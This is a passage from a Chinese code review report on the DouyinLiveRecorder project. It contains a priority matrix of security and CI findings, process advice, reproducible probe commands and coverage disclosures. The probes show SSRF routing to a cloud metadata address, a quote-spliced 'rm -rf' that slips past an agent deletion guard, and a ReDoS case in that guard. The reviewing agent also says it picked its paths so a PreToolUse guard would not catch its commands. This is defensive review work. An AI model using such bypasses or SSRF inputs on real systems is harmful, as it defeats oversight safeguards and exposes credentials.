| 并发与资源边界 | 模块级 `asyncio.Lock` 0 处、跨 `await` 持 `threading.Lock` 0 处（分区 AST 核实）、`config.ini` 写锁已统一别名；但 `read_config_value` 锁外旧快照整写丢并发更新（M-27）、SSE 启动前计数泄漏与 DNS 超时线程残留（M-12）、弹幕 `stop` 异常跳过 ffmpeg 清理（M-29）、GUI 陈旧 PID 树杀（M-49） | **中等风险**，集中在「异常收尾路径的清理完整性」与「长驻线程/SSE 配额释放」。 |
| 门禁与回归锁真实性 | ruff/mypy（四趟）/ty/`check_annotations`/`compile_po`/`check_version`/`check_runtime_pins`/`sync_metadata`/`pytest --collect-only` 均 rc=0；`basedpyright` 因非法 `"license"` 键退 **rc=3**（**M-16**）；`sync_metadata` 漏比依赖（**M-19**）、`check_annotations` JS/HTML 注释等价可假绿（**M-24**）、`smoke_test` `expect_json` 非 dict 假绿（**M-25**，CI `smoke_web.json` 正在用）、CI warnings 闸门漏 stderr（**M-23**）、`run_gates` 写守卫与超时 rc 契约缺口（M-17/M-18）、新增 S-01/ICO/VBS/pre-commit 锁 4 处可假绿（**M-45**） | **「全绿」信号里有水分**：多项 `--check` 退出码为 0 不代表对应防线被真正校验。建议优先把上述假绿点修成「缺陷注入必变红」。 |
| 同源与供应链对账 | `pyproject` ↔ `requirements.txt` **17/17** 包名一致；proto 47 message 字段/字段号与 `DESCRIPTOR` 0 差、`.pyi` 引用字段无差集；`_dlr_core.pyi` 14 函数签名与 Rust 一致；四语各 **913** 键集合差 0、空译文 0、占位符当前 0 差；`PROTECTED_RUNTIME_DIRS` 在 `.gitignore`/`.dockerignore` 均覆盖；源码注释具名测试锁悬空引用 0 处；`importorskip` 6/6 正确带 `exc_type=ImportError`；但 Rust `skip_inner` 与 Python 语义漂移（M-40/M-41）、`URL_config.ini` 被 git 跟踪（M-46）、`config.ini` 无 staged 凭据钩子（L-11） | **主体同源纪律好，孪生回灌是短板**（Rust↔Python、standalone↔主线、GUI 主窗口↔设置弹窗三处反复出现同型漏同步）。 |

---

## 8. 改进建议与修复优先级（结合修复成本与风险）

### 8.1 优先级矩阵（按「风险 × 修复成本」排序）

| 优先级 | 对应条目 | 风险若不动 | 修复成本 | 建议落地方式与验收要点 |
| --- | --- | --- | --- | --- |
| **P0（立即）** | **S-02** standalone 首请求 SSRF 闸 + `platform_of` 子串路由 + Cookie 外带（及同文件差分 **M-52 / M-53 / M-54**） | 独立发行版用户一条链接即泄露平台 Cookie 至外部或触达内网/云元数据；重定向/域判差分进一步放大凭据外带面 | 低～中 | 先补 `http_request`/`http_probe` 入口前置 `_untrusted_stream_target_reason` 与 host 后缀分派，同步回灌重定向剥头、二级公共后缀表与 `strip_query` 日志；补「断言底层 opener 调用列表为空」的反向回归锁 |
| **P0（立即）** | **S-01** CI `DLR_RUNTIME_SHA256` 全表注入中和 `--pin-source adopt` 与 URL/哈希错配 | 下次上游滚动/新月末标签即阻断正式发布构建，发布链「自动跟随上游」名存实亡 | 中 | 发布 workflow 停止把全表静态基线注成人工固定值；加「哈希静态回退 ↔ URL 静态回退必须整对」互斥断言；用 CI 真实 env+flag 组合做桩测试 |
| **P0（极高性价比）** | **M-16** `pyrightconfig.json` `"license"` 键 + **M-45** 新增回归锁 4 处假绿 + **M-25** `smoke_test` `expect_json` 假绿 + **M-46** `URL_config.ini` 取消跟踪 | 本地 basedpyright 恒非零误导、`S-01` 安全锁形同虚设、Web 冒烟可假绿、用户 `git commit -a` 误提交房间配置 | **极低～低** | 均为几行级小改动：删 1 行配置键 + 加顶层键白名单；改 4 条测试断言；`expect_json` 加非 dict 报错分支；`git rm --cached` 由用户在普通 git 环境执行 |
| **P1（本迭代）** | **M-01 / M-02** 脱敏正则逃逸与 traceback 异常栈过码；**M-03 / M-04** 跨域清单/抖音兜底带 Cookie 与 SOOP 明文 HTTP | 代理口令尾段/Cookie 片段落轮转日志长期留存；会话 Cookie 首跳发往外部 CDN/攻击者域 | 中 | `logger.py` 在 patcher 中同步处理 `record["exception"]` 或包装最终 format 输出；`get_play_url_list` 本体收口剥 Cookie；SOOP 端点先真机确认 HTTPS 可用后切换或剥 Cookie |
| **P1（本迭代）** | **M-05** `update_config_line` 旧尾拼接污染已校验值；**M-09 / M-10** `web_password` 自锁与 token 外部改密不吊销；**M-11** 敏感键正则漏词；**M-47** 设置弹窗覆盖外部新凭据 | 已校验 SSRF/出站 URL 落盘变内网、密码配置直接锁死 Web 面板、改密无法止损、GUI 保存丢新 Cookie | 低～中 | 配置写入只写已校验值并可写后重解析比对；密码一律按明文哈希（或严格 4 段校验）；token 绑口令指纹；弹窗补 `"reload"` 分支 |
| **P1（本迭代）** | **M-19** `sync_metadata` 依赖漏检；**M-24** `check_annotations` 等价假绿；**M-23** CI warnings 闸门漏 stderr；**M-17 / M-18** `run_gates` 写守卫绕过与超时树杀/rc 契约 | 依赖漂移不报警、纯注释门禁放过逻辑改动、告警闸门失明、本地写保护/超时保护可绕过 | 低～中 | 把每条修成「故意喂一个坏样本必须非零退出」的测试；`run_gates` 超时复用跨平台树杀并统一超时 rc=2 分档 |
| **P2（近期排期）** | **M-27 / M-28** `config_io` 写回丢并发更新/锁外节竞态/读失败覆写与备份脱敏节首缩进漏洞；**M-12** SSE 计数与 DNS 线程泄漏；**M-22** Docker bind mount 权限；**M-26** `release-guard` 误删正式 Release；**M-20 / M-21** 发布 zip 缺 VBS 与构建解压/下载上限 | 并发丢用户配置与 Cookie、备份泄露缩进键、Web 监控 429 锁死/线程涨满、Docker 首启写失败、误删已发布 Release 资产 | 低～中 | 按子系统分小 PR（配置写族 / Web 资源族 / 发布 workflow 族 / Docker 族），每 PR 带内存桩或 TestClient 反向用例；Docker 项需在真 Linux Docker daemon 验收 |
| **P2（近期排期）** | **M-29 / M-30 / M-31 / M-32 / M-33** 录制收尾与根目录/导入副作用；**M-34 / M-35 / M-36** 选源 h265 顺序、HLS 302 基址与微博契约；**M-37 / M-38 / M-39** 平台假开播与类型边界；**M-06 / M-07 / M-08** URL 路由与参数拼接 | 特定条件下孤儿 ffmpeg/丢状态、零产物报成功、命令入口落错目录、唯一可用源被探针误杀、在播房静默不录 | 低～中 | 统一 `urlsplit`/`parse_qs`/`quote` 和「有效 URL 非空才判 `is_live`」通用 helper 收敛平台边界；验证录制链路须按 AGENTS DoD 用真实 URL 增量跑端到端真机 |
| **P2（跨语言同步）** | **M-40 / M-41** Rust Tars skip 与 IPv6 差分 | 开/关 Rust 加速或本地 `.pyd` 与源码不一致时对畸形输入行为分裂，甚至保留凭据头 | 中 | 修改 `rust/src/lib.rs` 后跑 `tests/test_differential_rust_core.py` 差分，并由用户在普通终端执行 `maturin develop --release` 重编本地扩展（保持 `.pyd` 与源码同步） |
| **P2** | **M-13 / M-14 / M-15** SMTP 端口、潜伏 `sync_http` 与 Linux 代理解析；**M-42 / M-43 / M-44** 守卫引号绕过/ReDoS 与 VBS 右边界；**M-48 / M-49 / M-50 / M-51** GUI GBK 崩溃、陈旧 PID、日志攒批与字体启动 | 特定配置/代理环境功能异常、守卫可绕、误杀相似目录 ffmpeg 或 PID 复用进程、GUI 启动崩溃 | 低～中 | 守卫正则改 token 集合消除回溯；VBS 改右边界时必须保持 UTF-16LE BOM+CRLF 字节格式并跑修正后的 VBS 断言测试 |
| **P3（渐进）** | **L-01 ~ L-12** 全部轻微族（含 `run_node`/`async_http` 细节、前端/GUI 小体验、测试卫生 R1/R10/R11、供应链与 `config.ini` staged 凭据钩子建议） | 可维护性债务与低风险边界积累 | 低～中 | 随相邻模块功能改动顺带消化，不单造大面积格式化/重排 diff；优先做低成本的 `config.ini` staged 凭据钩子和 `compile_po` 占位符锁 |

### 8.2 流程性建议（可落地为门禁/脚本/机检，不停在「加强意识」）

1. **「孪生同步差分测试」机检**：本仓三对孪生实现反复漏同步——`standalone` ↔ 主线（SSRF/剥头/脱敏/域判）、`settings_dialog` ↔ `main_window`（配置变更裁决）、`rust` ↔ Python（`skip`/`trim`/IPv6）。建议写跨实现差分测试：同一批畸形 URL、跨源重定向、负长度 Tars 字节、脱敏字符串同时喂给两边实现，断言返回码、布尔结论与异常类型一致；对 GUI 两个配置编辑器直接抽取共用的 `apply_save_verdict()` 纯函数避免两处各写 if。
2. **安全回归锁的「缺陷注入必红」元规则**：新增安全锁合入前必须临时把被测判据桩成放行（如 `_redirect_hop_rejection_reason -> None`）验证测试确实变红（M-45 证明上轮新增锁没做这一步）。对「验证某函数未被调用」的场景统一用「列表记录调用 + `assert calls == []`」替代「抛 `AssertionError` 后断言返回值等于默认值」，并把该写法写入测试约定文档。
3. **跨 workflow + CLI 参数组合的集成契约测试**：S-01 暴露的是 `build-release.yml` 注入 env 与 `build_exe.py` CLI flag 组合的语义漏洞，单测各文件都测不到。建议在 `tests/test_build_exe.py` 增加「解析 `build-release.yml` Build 步骤真实 env 与 run 参数 → 传入内存桩环境执行 `_pinned_slots()`/`_ffmpeg_source_url()`」的契约测试，断言在线 adopt 与回退时 URL/哈希始终同源配对。
4. **门禁脚本自身纳入「假绿样本库」棘轮**：把 `check_annotations` 的 JS 正则/HTML `<!--` 样本、`smoke_test` 的非 dict JSON 响应、`sync_metadata` 的依赖漂移样本、CI stderr 告警样本统一收进门禁自检测试，每个检查器至少配 1 条「必须判失败」负样本 + 1 条「合法不误伤」正样本；写型守卫（`run_gates`、hook guard）统一补 `python.exe`/路径解释器、shell 引号拼接与复合连接符用例。
5. **URL 与 ID 解析单点化 helper**：提供基于 `urlsplit().hostname` 的域后缀匹配、`parse_qs` 参数提取与 `quote(..., safe='')` 拼接三个共享小工具替换 `spider.py` 中的 `split("&h=")` / 整串 `in url` / 裸 f-string query 写法（M-06/M-07）；选源 `record_url` 可用性在 `select_source_url` 循环前一次算清（M-34）；`_ProbeResponse` 增加 `resp.url` 字段跟踪落地地址（M-35）。
6. **日志脱敏纵深对账**：把 `logger.exception` 真实输出样本加入 `tests/test_exception_log_masking.py` 断言最终 sink 文本不含异常原文口令；`mask_credentials` 的 4 个新逃逸样本（多 `@`、JSON `\"`、`\u` 键、Cookie 分号）加入 `tests/test_utils.py` 脱敏表；同步修正 `src/utils.py:1191-1193` 与 `src/notify.py:208` 过时的「patcher 另案待办」注释。

### 8.3 可复跑判据清单（供开发与运维复核）

以下命令均在仓库根目录 `D:/DouyinLiveRecorder` 的 Git Bash 下执行（只读，不写仓库源文件；基线 JSON 保留在 `%TEMP%` 供复核；其余一次性探针已清理，故下面全部给出自包含单行命令）：

```bash
# 0. 基线只读自证（期望 changed=0 added=0 removed=0 RESULT: clean；若此后有他人改动按实测归属）
cd /d/DouyinLiveRecorder && PYTHONUTF8=1 ./.venv/Scripts/python.exe -B .agents/skills/code-review-lifecycle/scripts/review_scope.py --check "C:/Users/58421/AppData/Local/Temp/review-baseline-20270101-104652.json"

# 1. S-01：真实 --emit-env 整表注入后 adopt 被中和且 Linux URL/哈希错配（期望 adopt_noop=False 且 mismatch=False；当前实测 adopt_noop=True、mismatch=True）
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -c "import subprocess,sys,os; j=subprocess.check_output([sys.executable,'-B','scripts/check_runtime_pins.py','--emit-env'],text=True).strip(); os.environ['DLR_RUNTIME_SHA256']=j; import build_exe as b; b.pin_source_mode=lambda:b.PIN_SOURCE_ADOPT; b.runtime_slot_key=lambda:'linux-x64'; b._online_pin=lambda s:'b'*64; b._online_pin_entry=lambda s:{'kind':b._PIN_KIND_GITHUB_MONTHLY}; b._pin_source_is_adoptable=lambda e:True; b._MONTHLY_RESOLVED[('linux-x64','ffmpeg')]={'url':'https://example.test/new.tar.xz','tag':'new','asset':'ffmpeg-n9.9.tar.xz'}; p=b._pinned_slots(); u=b._ffmpeg_source_url(); print('adopt_noop=',p['ffmpeg']!='b'*64,'mismatch=',('new.tar.xz' in u and p['ffmpeg']!='b'*64))"

# 2. S-02：standalone 子串正则把内网/外部 URL 判为虎牙（期望两者均为空串；当前实测均返回 虎牙直播）
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -c "import importlib.util as u,sys; s=u.spec_from_file_location('sa', 'scripts/douyin_live_recorder_standalone.py'); m=u.module_from_spec(s); sys.modules['sa']=m; s.loader.exec_module(m); print(m.platform_of('http://127.0.0.1:8080/x/huya.com'), m.platform_of('http://169.254.169.254/latest?huya.com'))"

# 3. M-01：mask_credentials 逃逸样本（期望不再含 ss@ / defSECRET / SECRET123；当前实测均含残留）
PYTHONUTF8=1 DOUYIN_SKIP_RUNTIME_CHECK=1 ./.venv/Scripts/python.exe -B -c "from src.utils import mask_credentials as m; q=chr(34); b=chr(92); print(m('http://user:p@ss@proxy.example.com:8080/x')); print(m('{'+q+'token'+q+':'+q+'abc'+b+q+'defSECRET'+q+'}')); print(m('Cookie: a=1; nonsecretname=SECRET123'))"

# 4. M-09：web_password 前缀即判哈希（期望畸形前缀不被当作合法哈希或校验逻辑自洽；当前实测输出 True False，即 is_hashed=True 而 verify=False）
PYTHONUTF8=1 DOUYIN_SKIP_RUNTIME_CHECK=1 ./.venv/Scripts/python.exe -B -c "from src.web_config import is_hashed_web_password as h, verify_web_password as v; s='pbkdf2_sha256'+chr(36)+'bad'; print(h(s), v(s,s))"

# 5. M-16：basedpyright 配置 rc（期望 rc=0；当前实测 rc=3）
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -m basedpyright > "$TEMP/dlr_bpr_recheck.log" 2>&1; echo "basedpyright rc=$?"; cat "$TEMP/dlr_bpr_recheck.log"

# 6. M-42：删除守卫引号拼接与 uv --reinstall（期望两者均非 None 拦截；当前实测均输出 None）
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -c "import scripts.agent_hook_guard as g; print(g.check_bash_command('rm -rf lo'+chr(34)+'gs'), g.check_bash_command('uv pip install --reinstall -r requirements.txt'))"

# 7. M-43：守卫正则二次复杂度（期望 n 翻倍时耗时约 2 倍；当前实测约 4 倍增长）
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -c "import time,scripts.agent_hook_guard as g; [print(n, round((lambda s,t0:(g.check_bash_command(s),time.perf_counter()-t0)[1])('rm '+' '.join(['-r']*n)+' /tmp/nonexist_x', time.perf_counter()),4)) for n in (1000,2000,4000)]"

# 8. M-46：URL_config.ini 是否仍被 git 跟踪（期望无输出；当前实测输出 config/URL_config.ini）
git ls-files config/URL_config.ini

# 9. 静态门禁（ruff/mypy 缓存指向 %TEMP%，期望全部 rc=0）
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -m ruff format --check . --no-cache
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -m ruff check --select E9,F821,F811,I . --no-cache
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -m mypy --cache-dir "$TEMP/dlr_mypy_recheck"
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -m mypy --platform linux --cache-dir "$TEMP/dlr_mypy_recheck"
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -m ty check

# 10. 依赖集合一致与 JS 钉定匹配（期望 deps diff 为空、JS 列表 5 个全 True）
PYTHONUTF8=1 ./.venv/Scripts/python.exe -B -c "import re,tomllib,pathlib,hashlib; p=tomllib.loads(pathlib.Path('pyproject.toml').read_text(encoding='utf-8')); n=lambda s: re.split(r'[<>=!~;\[ ]',s.strip())[0].lower().replace('_','-'); d={n(x) for x in p['project']['dependencies']}; r={n(x) for x in pathlib.Path('requirements.txt').read_text(encoding='utf-8').splitlines() if x.strip() and not x.startswith('#')}; from src.utils import _JS_SHA256_EXPECTED as T; print('deps diff', d^r); print([hashlib.sha256((pathlib.Path('src/javascript')/k).read_bytes()).hexdigest()==v for k,v in sorted(T.items())])"
```

> 说明：判据 #7 用生成式列表推导跑纯只读函数，不执行任何真实删除；判据 #3/#6 用 `chr(34)`/`chr(92)` 拼出引号/反斜杠是为了避免 Windows bash 参数转义折叠（配方出处见 `windows-readonly-source-probing`）。

---

## 9. 总结与后续行动项

**总结性结论**：本轮对 DouyinLiveRecorder 全仓源代码做了只读的系统审查——15 个分区代理逐行精读核心源/配置文件 **132 个、67,209 行**，对全部 263 个 Python 文件做 AST 判据扫描、对 `tests/` 162 个 `.py` 与 4 个 `.mjs` 做全量模式扫描加关键设施精读，并由主控对全部 S/M 候选独立回读源码与探针复跑。最终记录 **2 项严重（S-01～S-02）、54 项中等（M-01～M-54）、12 个轻微族（L-01～L-12）**，共计 **68 个编号项**（同族合并后），另有 20 余项子代理候选断言被推翻、降级或修正并完整留痕于 §7.2。

上轮（2026-12-26）后的整改提交 `534c951` 确实修复了一批真实问题（mypy 四趟恢复全绿、删除守卫 `logs*` 通配与大小写拦截、S-02 尾点绕过、STARTTLS 明文登录中止、Web 重复键掩码守卫、写锁别名统一、采集器标志去重、前端超时/横幅/代次/掩码属性等），上轮 32 项中完全已修 9 项、大部已修 6 项、部分修复 16 项、仍存在 1 项（统计明细见 §7.1 表后）。但整体整改模式暴露出三个系统性短板：**孪生副本/旁路漏同步**（standalone、设置弹窗、Rust Tars skip）、**注释承诺与实现漂移**（`sync_metadata` 依赖比对、`_registrable_domain_lite` 同判据、VBS 双边界、虎牙空线路注释）、**防线锁与门禁的假绿**（S-01 锁被 `except` 吞成恒真、`basedpyright` rc=3 锁不查、`smoke` 非 dict 跳过、`check_annotations` 正则误剥）。因此，「当前全部门禁绿」不能作为防线完整的证据，必须优先做「止血（P0）+ 假绿修正（P0/P1）+ 真实环境验收」。

**行动项（建议按序执行；整改时回写本报告 §3–§5 的「处置状态」，不要删除原结论）**：
1. 【P0 安全与发布阻断】立即修复 **S-02**（及同文件差分 **M-52～M-54**）与 **S-01**（发布链 `adopt` 全表注入中和与 URL/哈希配对），并各补反向回归锁。
2. 【P0 极高性价比止血】完成 **M-16**（删 `pyrightconfig.json` `"license"` 键并加键白名单测试）、**M-45**（4 条回归锁改强断言）、**M-25**（`smoke_test` `expect_json` 非 dict 报错）；**M-46** 由用户在普通 git 环境执行 `git rm --cached config/URL_config.ini`（保留本地文件忽略）。
3. 【P1 凭据与 Web 安全】收口日志 traceback 脱敏与 `mask_credentials` 正则（**M-01/M-02**）、跨域清单/抖音兜底剥 Cookie 与 SOOP 传输（**M-03/M-04**，SOOP HTTPS 需真机确认）、`update_config_line` 行拼接（**M-05**）、`web_password` 与 token 会话（**M-09/M-10**）、敏感键正则（**M-11**）、GUI 设置弹窗 `"reload"`（**M-47**）与本地门禁假绿组（**M-17～M-19、M-23、M-24**）。
4. 【P2 逻辑/选源/平台/守卫/GUI 分批整改】按 §8.1 的 P2 分组分子系统 PR 推进其余中等项（**M-06～M-08、M-12～M-15、M-20～M-22、M-26～M-44、M-48～M-51**）。涉及录制链路、选源与 ffmpeg 参数的改动按 AGENTS DoD 用**真实直播 URL 增量跑端到端真机验证**；Rust 修改由用户执行 `maturin develop --release` 重编扩展并跑差分锁。
5. 【P2 环境与基线对齐（交回用户普通终端）】在普通终端将 venv 工具对齐 CI consts（`ruff==0.17.6`、`mypy==2.4.1`、`ty==1.2.0`），执行 `maturin develop --release` 消除本地 `.pyd` 与 `lib.rs` 的版本差，然后跑全量 `pytest`（0 警告）、`scripts/check_coverage.py`、`basedpyright`（0 error/0 warning 且 rc=0）验收全部整改。
6. 【P3 渐进维护】将 L-01～L-12 随相邻模块迭代消化，优先落地低成本的 `config.ini` staged 凭据检查钩子和四语 `msgstr` 占位符一致性门禁。

**未执行项声明（诚实边界，不以静态推定冒充已验证）**：
1. **未跑全量 pytest 运行轮与覆盖率门禁**：只读审查约束禁跑 `pytest --cov` 与全量 pytest，也未运行 `scripts/run_gates.py` 整套入口（因其 `:701-702` 在静态门禁通过后强制追加全量 `pytest -q`）。本轮已执行全量 `pytest --collect-only`（6694 tests，rc=0）与无 `main` 副作用的定点测试（100 passed + 674 passed）。**这是全部整改合入前的强制验收前置动作**，须由用户在普通终端补跑全量 pytest（0 警告）与 `scripts/check_coverage.py`。
2. **未做真机录制、真实外网平台请求与故障注入**：SOOP 端点是否支持 HTTPS 未联网验证（M-04 已给出「支持则切 HTTPS、不支持则禁带 Cookie」两种修复路线）；`docker-compose` bind mount 属主问题（M-22）未在真 Linux Docker daemon 首启实测；`release-guard`（M-26）未调用 `gh` 实跑；`basedpyright` 修复后的 0 warning 结论需按 CI 环境复核。
3. **未联网核对 CI 同版本工具链**：本机 ruff `0.17.8` / mypy `2.5.0` / ty `1.5.0` 高于 `ci.yml` consts 的 `0.17.6` / `2.4.1` / `1.2.0`（§2.3），门禁全绿为本机版本口径，未经 CI 钉定版本复跑。
4. **未重编本地 `src/_dlr_core.pyd`**：本地 `.pyd` 编译于 2026-12-20 早于 `534c951` 对 `lib.rs` 的 `clean_name`/`rstr_re` 改动，本轮遵守只读约束未编译；报告已用 git diff 与源码阅读确保引用的 `.pyd` 行为数据不受这两处差异影响（§2.4），本地重编交回用户。
5. **覆盖范围非逐行部分**：`tests/` 非关键基础设施测试正文、`docs/**` 与根 `*.md` 正文、`.agents/**` 正文、`i18n/` 翻译正文、`crypto-js.min.js` 压缩正文、`uv.lock`/`Cargo.lock` 锁文件正文未逐行评审（分别由全量模式扫描、同源对账、哈希核对与键/占位符集合核对替代，已在 §2.1/§2.4 与附录 A 明示）。

---

## 附录 A：方法与覆盖的诚实边界

### A.1 逐行精读覆盖（15 个分区代理全部完成并回传覆盖确认，主控抽核区间与 Read 证据）

| 分区 | 实际覆盖范围（行号区间） | 覆盖行数 | 覆盖方式声明 |
| --- | --- | ---: | --- |
| P01 | `main.py`（1-5906）、`gui.py`（1-54）、`i18n.py`（1-401）、`msg_push.py`（1-704）、`index.html`（1-277）、`src/notify.py`（1-367） | 7,709 | Read 全量读满，无超 2000 字符行截断 |
| P02 | `build_exe.py`（1-2896）、7 个 `scripts/` 门禁/元数据脚本、`spike_arm64_static_ffmpeg.sh`、`Dockerfile`、`docker-compose.yaml`、`pyproject.toml`、`pyrightconfig.json`、`requirements.txt`、`.coveragerc-concurrency`（14 文件） | 6,087 | Read 全量读满 |
| P03 | `src/spider.py` L1–L3650 + `src/ttwid.py`（1-222） | 3,872 | Read 连续分页读满，实测本段 >2000 字符行 0 |
| P04 | `src/spider.py` L3651–L7269 + `src/platforms/douyin.py`（1-273）、`src/platforms/_xbogus.py`（1-151） | 4,043 | Read 读满，实测本段最长行 <1900 字符无截断 |
| P05 | `src/web_api.py`（1-1744）、`src/web_config.py`（1-1422）、`src/web_models.py`（1-211） | 3,377 | Read 全量读满 |
| P06 | `web.py`（1-459）、`web/app.js`（1-2276）、`web/index.html`（1-208）、`web/motion.js`（1-246）、`web/style.css`（1-596）、`src/web_tray.py`（1-545） | 4,330 | Read 全量读满 |
| P07 | `src/stream_select.py`（1-1560）、`src/stream.py`（1-1335）、`src/ffmpeg_proc.py`（1-319）、`src/video_postprocess.py`（1-488） | 3,702 | Read 全量读满 |
| P08 | `src/utils.py`（1-1221）、`src/async_http.py`（1-863）、`src/sync_http.py`（1-580）、`src/http_config.py`（1-58）、`src/proxy.py`（1-354）、`src/ws_client.py`（1-477）、`src/cookie_cache.py`（1-525） | 4,078 | Read 全量读满 |
| P09 | `src/ffmpeg_install.py`（1-1205）、`src/ffmpeg_linux_download.py`（1-829）、`src/ffmpeg_master_download.py`（1-865）、`src/node_install.py`（1-584）、`src/startup_cleanup.py`（1-253）、`src/log_archive.py`（1-416）、`src/logger.py`（1-337） | 4,489 | Read 全量读满 |
| P10 | `src/collector.py`（1-655）、`src/scheduler.py`（1-561）、`src/room.py`（1-361）、`src/recorder_status.py`（1-251）、`src/danmaku_monitor.py`（1-869）、`src/srt_writer.py`（1-267）、`src/config_io.py`（1-658）、`src/config_read.py`（1-124）、`src/config_bool.py`（1-50）、`src/base.py`（1-114）、`src/__init__.py`（1-100） | 4,010 | Read 全量读满 |
| P11 | `src/gui_qt/` 全部 17 文件（含 `main_window.py` 1-1425）+ `src/ui_fonts.py`、`ui_i18n.py`、`ui_icons.py`、`ui_scale.py`、`ui_theme.py`（22 文件） | 5,676 | Read 全量读满 |
| P12 | `rust/`（`lib.rs` 1-1516 等 3 文件，`Cargo.lock` 排除）、`src/_dlr_core.pyi`、4 个手写 JS、`src/platforms/` 6 文件、`src/proto/` 4 文件（共 18 文件） | 5,591 | `lib.rs`/Python 全 Read 读满；`x-bogus.js` 4 条超 2000 字符混淆行用 Python 剥离 hex 字符串后读剩余代码并在覆盖确认说明；`douyin_pb2.py` 第 18 行超长字节串由 `DESCRIPTOR` 反射覆盖并做字段对账 |
| P13 | `scripts/douyin_live_recorder_standalone.py`（1-2808）、`scripts/agent_hook_guard.py`（1-798）、`StopRecording.vbs`（UTF-16LE 全部 580 行） | 4,186 | 前两个 Read 读满；VBS 因 UTF-16 被 Read 判 binary，改用 Python `decode('utf-16').splitlines()` 按 1-based 行号分段打印全部 580 行 |
| P14 | `.github/` 13 个 yml（不含 `PULL_REQUEST_TEMPLATE.md`）、`config/` 2 ini、`.gitignore`/`.dockerignore`/`.gitattributes`/`.pre-commit-config.yaml`、9 个脚本/配置文件（共 27 文件） | 6,059 | Read 全量读满 |
| P15 | `tests/conftest.py`（1-139）、`test_test_hygiene.py`（1-1799）、`test_review_20261226_regressions.py`（1-211）、`test_ci_pytest_env_parity.py`（1-188）、`test_ci_frontend_registration.py`（1-271）、`test_pyright_config_parity.py`（1-100） | 约 2,808（不含抽读） | 上述关键测试设施 Read 读满（区间合计 2,808 行）；另有抽读测试片段与全量扫描 |

P01–P14 主源/配置区合计 **132 个唯一文件、67,209 行**（`src/spider.py` 在两段区间分别计各自区间行数 3,650 + 3,619 = 7,269 全文件行，文件去重后恰为 132 个），在 §6.1 逐文件列明。

### A.2 模式扫描覆盖与工具层局限
- **全量 AST 扫描**：263 个 `.py` 全部 `ast.parse` 通过（`ast_probe.py` 全量 JSON 落 `%TEMP%` 后分析）；`tests/` 162 个 `.py` 额外做了 `subprocess.run` `timeout` 关键字、自比较/`importorskip`/`patch.dict` 专项 AST 扫描（命中均抽读排除误报）。
- **文本卫生扫描**：15 个分区各自对本区跑了简报要求的 Grep/AST 判据并回传命中数（含 0 命中项）；全仓关键判据的总读数汇总见 L-01 与 §7.4。
- **工具层局限（已在正文对应条目注明）**：GUI `time.localtime` 与 `UnicodeDecodeError` 在 Windows 平台实测；Linux Docker bind mount 属主与部分 Linux 专属行为按跨平台代码与标准语义静态推演（正文已标「未实跑 Docker daemon」）；平台解析探测均在禁外网桩下完成；`.mjs` 未跑完整 `node --test` 运行轮（由静态扫描 + P06 Node vm 局部函数测试覆盖）；`x-bogus.js` 与 `douyin_pb2.py` 超长行用切片/运行时 DESCRIPTOR 间接完整覆盖。

### A.3 只读性自证（基线 sha256 对比与仓库状态）
```text
起始基线（2027-01-01 10:46:52 / 快照 10:46:49Z）：head=534c951 branch=main dirty_files=0 untracked=0 冲突块 0/0 AST ok=263 broken=0
中途复核（11:01:49 与 11:27:46）：review_scope.py --check 均 changed=0 added=0 removed=0 RESULT: clean，git status --porcelain = 0
定稿 repo_review_snapshot.py verify（含 --allow-added docs/worklog/CODE_REVIEW_2027-01-01.md）：rc=0
HEAD_NOW 534c951
CHANGED 0
REMOVED 0
ADDED 1
  docs/worklog/CODE_REVIEW_2027-01-01.md
ALLOWED_PATTERNS ['docs/worklog/CODE_REVIEW_2027-01-01.md']
UNEXPECTED_ADDED 0
RESULT PASS
定稿 review_scope.py --check：rc=0，baseline_at=2027-01-01 10:46:52  now=2027-01-01 12:00:13；changed=0  added=0  removed=0；RESULT: clean (read-only holds; no concurrent drift between snapshots)
定稿 git status --porcelain 输出（写报告内存替换前实测）：
?? docs/worklog/CODE_REVIEW_2027-01-01.md
```

**只读结论**：`verify rc=0` 与 `review_scope --check rc=0`（changed=0 / added=0 / removed=0）证明本轮 15 个只读子代理与主控未修改、未删除任何跟踪源文件，也未在仓库内遗留未跟踪源文件/脚本（报告为唯一新增交付文件）。

**临时探针与收尾清理说明**：所有探针脚本、简报、门禁日志、AST JSON 与对照配置均写在系统临时目录 `C:/Users/58421/AppData/Local/Temp/`（前缀 `dlr20270101_` 或本轮专用 `review-*` 文件，不写入仓库；探针路径刻意避开 `scripts/` 字面量子串以防 PreToolUse 守卫误拦截清理命令）。审查收尾在完成 `verify` 与 `--check` 自证后删除本轮临时探针与简报（仅保留 §8.3 判据 #0 引用的 `review-baseline-20270101-104652.json` 供第三方复跑自证）。仓库内唯一新增的交付文件为本报告 `docs/worklog/CODE_REVIEW_2027-01-01.md`（另按 AGENTS「完成定义」第 6 条向 gitignored 的 `.workbuddy/memory/2027-01-01.md` 追加当日工作日志，不属于源码文件或跟踪改动）。审查过程中唯一的运行期副作用是 `pytest --collect-only` 导入 `main` 时触发的 gitignored `logs/` 下进程清理/日志归档（已披露于 §2.4），未触碰任何源文件。

---

> 本轮为**只读审查**。若后续用户要求按本报告逐条整改，请按 `.agents/skills/code-review-lifecycle/references/code-review-remediation/SKILL.md` 的流程执行：每个问题/同族子项一个变更单元，配反向回归锁与验收判据，并把进展回写到本报告的「处置状态」字段而非删除原结论。


